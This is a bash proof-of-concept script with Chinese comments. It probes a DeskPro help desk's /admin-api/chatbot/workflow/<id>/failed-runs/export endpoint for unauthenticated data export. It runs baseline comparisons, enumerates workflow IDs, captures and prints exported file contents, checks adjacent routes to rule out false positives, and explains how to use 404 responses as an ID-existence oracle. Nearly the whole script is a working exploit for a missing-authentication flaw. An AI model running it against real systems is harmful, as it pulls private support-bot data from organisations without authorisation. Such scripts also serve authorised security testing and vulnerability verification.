#!/usr/bin/env bash
# DeskPro /admin-api/chatbot/workflow/<id>/failed-runs/export 未授权导出探测
# 判据: 200 + application/json + Content-Disposition: attachment = 未授权可达
#       404 text/html（Not Found 页）= 该 workflow id 不存在
# 前置: 无需 Cookie / Authorization / CSRF；HOST 解析不准时用 --resolve 钉源站 IP
#
# 用法: ./deskpro_chatbot_export_probe.sh <HOST> <ORIGIN_IP> [id...]
# 例:   ./deskpro_chatbot_export_probe.sh support.example.com 203.0.113.10 0 1 2 3 5 10 100
set -u
HOST="${1:?usage: $0 <HOST> <ORIGIN_IP> [id...]}"
IP="${2:?usage: $0 <HOST> <ORIGIN_IP> [id...]}"
shift 2 || true
IDS=("$@")
[ ${#IDS[@]} -eq 0 ] && IDS=(0 1 2 3 5 10 100)

RES=(--resolve "${HOST}:443:${IP}" --noproxy '*' -sk)
TMPD=$(mktemp -d)
trap 'rm -rf "$TMPD"' EXIT

echo "== 0) 基线对照: 同前缀 /admin-api/graphql 匿名应 401 (38B 'User unauthorized') =="
curl "${RES[@]}" -X POST -H 'Content-Type: application/json' \
  -d '{"query":"{__typename}"}' \
  -w '\n[graphql] HTTP %{http_code} bytes=%{size_download}\n' \
  "https://${HOST}/admin-api/graphql"

echo "== 0b) 基线对照: 不存在的 admin-api 路由应 404 text/html 兜底页 =="
curl "${RES[@]}" -o /dev/null \
  -w '[nope] HTTP %{http_code} type=%{content_type} bytes=%{size_download}\n' \
  "https://${HOST}/admin-api/zzq-no-such-route"

echo "== 1) 未授权导出探测 (存在 workflow id => 200 JSON 附件; 不存在 => 404 html) =="
for id in "${IDS[@]}"; do
  code=$(curl "${RES[@]}" \
    -H 'Accept: */*' -H 'Connection: close' \
    -D "${TMPD}/h" -o "${TMPD}/b" \
    -w '%{http_code}' \
    "https://${HOST}/admin-api/chatbot/workflow/${id}/failed-runs/export")
  size=$(wc -c < "${TMPD}/b" | tr -d ' ')
  ct=$(grep -i '^content-type:' "${TMPD}/h" | tr -d '\r' | head -n1)
  cd=$(grep -i '^content-disposition:' "${TMPD}/h" | tr -d '\r' | head -n1)
  printf '[id=%s] HTTP %s bytes=%s | %s | %s\n' "$id" "$code" "$size" "$ct" "$cd"
  head -c 300 "${TMPD}/b"; echo; echo '---'
  sleep 1
done

echo "== 2) 反假阳性: 相邻路由应为 404（若也 200 说明是兜底页） =="
for p in \
  "/admin-api/chatbot/workflow/1" \
  "/admin-api/chatbot/workflow/1/failed-runs" \
  "/admin-api/chatbot/workflows" \
  "/admin-api/chatbot/workflow/1/runs" ; do
  curl "${RES[@]}" -o /dev/null \
    -w "[adj] ${p} => HTTP %{http_code} type=%{content_type} bytes=%{size_download}\n" \
    "https://${HOST}${p}"
  sleep 1
done

echo
echo "判读:"
echo "  200 + application/json + Content-Disposition: attachment -> 路由存在且未鉴权"
echo "  404 + text/html -> workflow id 不存在（可据此做 ID 存在性 oracle）"
echo "  401/302/403 -> 该版本已补鉴权或被网关拦截"
echo "  想证明是'缺鉴权'而非'权限恰好等同匿名': 带任意低权会话 Cookie 重发，"
echo "  若响应与匿名 md5 完全一致且无 Set-Cookie，即说明该路由不做身份判定。"